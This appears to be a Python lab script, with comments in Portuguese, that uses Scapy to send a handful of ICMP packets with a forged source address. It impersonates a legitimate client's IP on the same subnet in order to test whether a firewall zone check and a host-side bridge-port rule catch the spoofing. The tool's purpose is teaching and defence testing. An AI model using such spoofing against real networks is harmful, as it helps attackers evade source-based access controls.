#!/usr/bin/env python3
"""Falsifica a origem com o IP do cliente, dentro da própria sub-rede (TP4).

O atacante (10.44.10.20) emite pedidos ICMP com origem 10.44.10.10, o IP
legítimo do cliente. Como essa origem pertence à zona de entrada, a verificação
de zona da firewall Python deixa passar. Só a regra no host (proteger-origem-tp4.sh),
que valida a origem pela porta real da bridge, apanha este caso.
"""

import argparse
import time

from scapy.all import ICMP, IP, send

DESTINO = "10.44.30.10"
ORIGEM = "10.44.10.10"  # IP legítimo do cliente, falsificado pelo atacante


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--count", type=int, default=3)
    args = parser.parse_args()
    if not 1 <= args.count <= 5:
        parser.error("Usa entre 1 e 5 pacotes.")

    for numero in range(1, args.count + 1):
        pacote = IP(src=ORIGEM, dst=DESTINO) / ICMP(type=8, code=0, id=0x5044, seq=numero)
        send(pacote, verbose=False)
        print(f"ICMP falsificado: {numero}/{args.count}, origem {ORIGEM} (cliente), "
              f"destino {DESTINO}", flush=True)
        time.sleep(0.2)


if __name__ == "__main__":
    main()
